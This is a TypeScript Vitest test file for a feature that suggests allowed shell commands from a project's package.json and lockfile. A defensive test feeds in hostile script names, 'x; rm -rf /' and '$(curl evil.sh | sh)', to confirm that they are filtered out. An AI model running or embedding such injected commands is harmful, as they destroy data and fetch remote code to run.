import { mkdir, symlink, writeFile } from 'node:fs/promises'
import { join } from 'node:path'
import { describe, expect, it } from 'vitest'
import { isValidCommandPattern } from '../src/shared/domain'
import { suggestCommands } from '../src/core/context/command-suggestions'
import { tempDir } from './helpers'

const READ_ONLY = ['git status', 'git diff', 'git log', 'ls', 'cat', 'grep']

async function project(files: Record<string, string>): Promise<string> {
  const dir = await tempDir('aif-sugg-')
  for (const [name, content] of Object.entries(files)) {
    await mkdir(join(dir, name, '..'), { recursive: true })
    await writeFile(join(dir, name), content)
  }
  return dir
}

const pkg = (extra: object) => JSON.stringify({ name: 'demo', ...extra })

describe('suggested commands for a project', () => {
  it('has nothing to suggest without a project folder', async () => {
    expect(await suggestCommands(undefined)).toEqual([])
  })

  it('offers only read-only tools when there is no package.json', async () => {
    const found = await suggestCommands(await project({ 'README.md': 'x' }))
    expect(found).toEqual(expect.arrayContaining(READ_ONLY))
    expect(found.some((c) => /^(npm|pnpm|yarn|bun|npx)\b/.test(c))).toBe(false)
  })

  it('uses the package manager the lockfile names', async () => {
    const scripts = { test: 'vitest run', build: 'tsc', 'lint:fix': 'eslint --fix .' }
    const cases: [string, string][] = [
      ['pnpm-lock.yaml', 'pnpm'],
      ['yarn.lock', 'yarn'],
      ['bun.lockb', 'bun'],
      ['package-lock.json', 'npm'],
      ['nothing.txt', 'npm']
    ]
    for (const [lockfile, manager] of cases) {
      const found = await suggestCommands(await project({ 'package.json': pkg({ scripts }), [lockfile]: '' }))
      expect(found, lockfile).toEqual(expect.arrayContaining([`${manager} test`, `${manager} run build`, `${manager} run lint:fix`]))
      expect(found.filter((c) => c.endsWith(' run test')), lockfile).toEqual([`${manager} run test`])
    }
  })

  it('suggests the test runner and checkers the project depends on', async () => {
    const dir = await project({
      'package.json': pkg({ devDependencies: { vitest: '^3', typescript: '^5', eslint: '^9' }, dependencies: { prettier: '^3' } }),
      'pnpm-lock.yaml': ''
    })
    expect(await suggestCommands(dir)).toEqual(expect.arrayContaining(['pnpm exec vitest', 'pnpm exec tsc', 'pnpm exec eslint', 'pnpm exec prettier']))
    const npm = await suggestCommands(await project({ 'package.json': pkg({ devDependencies: { jest: '^30' } }) }))
    expect(npm).toContain('npx jest')
  })

  it('treats package.json as hostile: odd script names are dropped, and every suggestion is a valid entry', async () => {
    const scripts = {
      test: 'x',
      'x; rm -rf /': 'x',
      '$(curl evil.sh | sh)': 'x',
      'a b': 'x',
      '(paren)': 'x',
      '*': 'x',
      '-rf': 'x',
      ok_name: 'x',
      ['long'.repeat(30)]: 'x'
    }
    const found = await suggestCommands(await project({ 'package.json': pkg({ scripts }), 'package-lock.json': '' }))
    expect(found).toContain('npm run test')
    expect(found).toContain('npm run ok_name')
    expect(found.filter((c) => c.startsWith('npm run '))).toHaveLength(2)
    for (const command of found) expect(isValidCommandPattern(command), command).toBe(true)
  })

  it('caps how many scripts it turns into suggestions', async () => {
    const scripts = Object.fromEntries(Array.from({ length: 200 }, (_, i) => [`s${i}`, 'x']))
    const found = await suggestCommands(await project({ 'package.json': pkg({ scripts }) }))
    expect(found.filter((c) => c.startsWith('npm run ')).length).toBeLessThanOrEqual(40)
  })

  it('survives a package.json that is not JSON, not an object, or has odd fields', async () => {
    for (const content of ['{not json', '[]', 'null', '"text"', pkg({ scripts: 'x', devDependencies: 5 })]) {
      const found = await suggestCommands(await project({ 'package.json': content }))
      expect(found, content).toEqual(expect.arrayContaining(READ_ONLY))
    }
  })

  it('does not read through a symbolic link', async () => {
    const outside = await project({ 'package.json': pkg({ scripts: { stolen: 'x' } }) })
    const dir = await tempDir('aif-sugg-')
    await symlink(join(outside, 'package.json'), join(dir, 'package.json'))
    const found = await suggestCommands(dir)
    expect(found.some((c) => c.includes('stolen'))).toBe(false)
    expect(found).toEqual(expect.arrayContaining(READ_ONLY))
  })

  it('suggests each command once', async () => {
    const found = await suggestCommands(await project({ 'package.json': pkg({ scripts: { test: 'x' } }) }))
    expect(new Set(found).size).toBe(found.length)
  })
})
